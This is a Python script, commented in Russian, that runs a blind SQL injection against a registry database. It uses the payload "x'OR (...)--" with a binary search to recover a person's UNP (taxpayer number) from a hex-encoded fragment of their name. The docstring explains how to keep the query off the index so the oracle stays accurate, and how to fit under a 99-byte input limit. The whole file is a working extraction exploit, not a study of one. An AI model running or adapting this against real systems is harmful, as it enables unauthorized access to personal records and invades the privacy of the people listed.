"""Двоичный поиск УНП строки реестра по hex-фрагменту ФИО (исправленная форма).

Предыдущая форма диапазона по UNP оптимизатор уводила в индекс: условие по
имени отсекало первые строки выборки, и ответ всегда был ложным. Здесь
предикат диапазона берётся по SUBSTR(UNP,1,8) — он лишает условие
индексности, план становится полным просмотром, и ответ честный:
«есть ли строка с такой фамилией и восьмизначным префиксом УНП не больше V».

Дальше девятая цифра УНП подбирается точечными пробами по полному УНП.

    python3 tools/grp/find_unp2.py CCE8F1F2E5F7
"""
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from agg import raw_condition  # noqa: E402

LOW = '00000000'


def cond_upto(hex_prefix, bound):
    return ("SUBSTR(UNP,1,8) BETWEEN '%s' AND '%s' "
            "AND INSTR(RAWTOHEX(FULL_NAME),'%s')" % (LOW, bound, hex_prefix))


def cond_exact(unp, hex_prefix):
    return ("UNP='%s' AND INSTR(RAWTOHEX(FULL_NAME),'%s')" % (unp, hex_prefix))


def probe(cond, timeout=240):
    payload = "x'OR (%s)--" % cond
    if len(payload.encode('utf-8')) > 99:
        raise ValueError('условие длиннее лимита: %d' % len(payload))
    ok, n, elapsed = raw_condition(cond, timeout=timeout)
    return ok, elapsed


def main():
    hex_prefix = sys.argv[1] if len(sys.argv) > 1 else 'CCE8F1F2E5F7'
    t0 = time.time()
    lo, hi = LOW, '99999999'
    step = 0
    while lo < hi:
        mid = '%08d' % ((int(lo) + int(hi)) // 2)
        ok, elapsed = probe(cond_upto(hex_prefix, mid))
        step += 1
        print('[%2d] префикс ≤ %s → %-4s (%.1fs)  всего %.0fs'
              % (step, mid, 'есть' if ok else 'нет', elapsed, time.time() - t0),
              flush=True)
        if ok:
            hi = mid
        else:
            lo = '%08d' % (int(mid) + 1)
    print('минимальный восьмизначный префикс УНП = %s (шагов %d, %.0f с)'
          % (lo, step, time.time() - t0), flush=True)

    for digit in '0123456789':
        unp = lo + digit
        ok, elapsed = probe(cond_exact(unp, hex_prefix))
        print('  УНП %s → %-4s (%.1fs)' % (unp, 'есть' if ok else 'нет', elapsed),
              flush=True)
        if ok:
            print('УНП = %s' % unp)
            return
    print('подходящий УНП не найден')


if __name__ == '__main__':
    main()
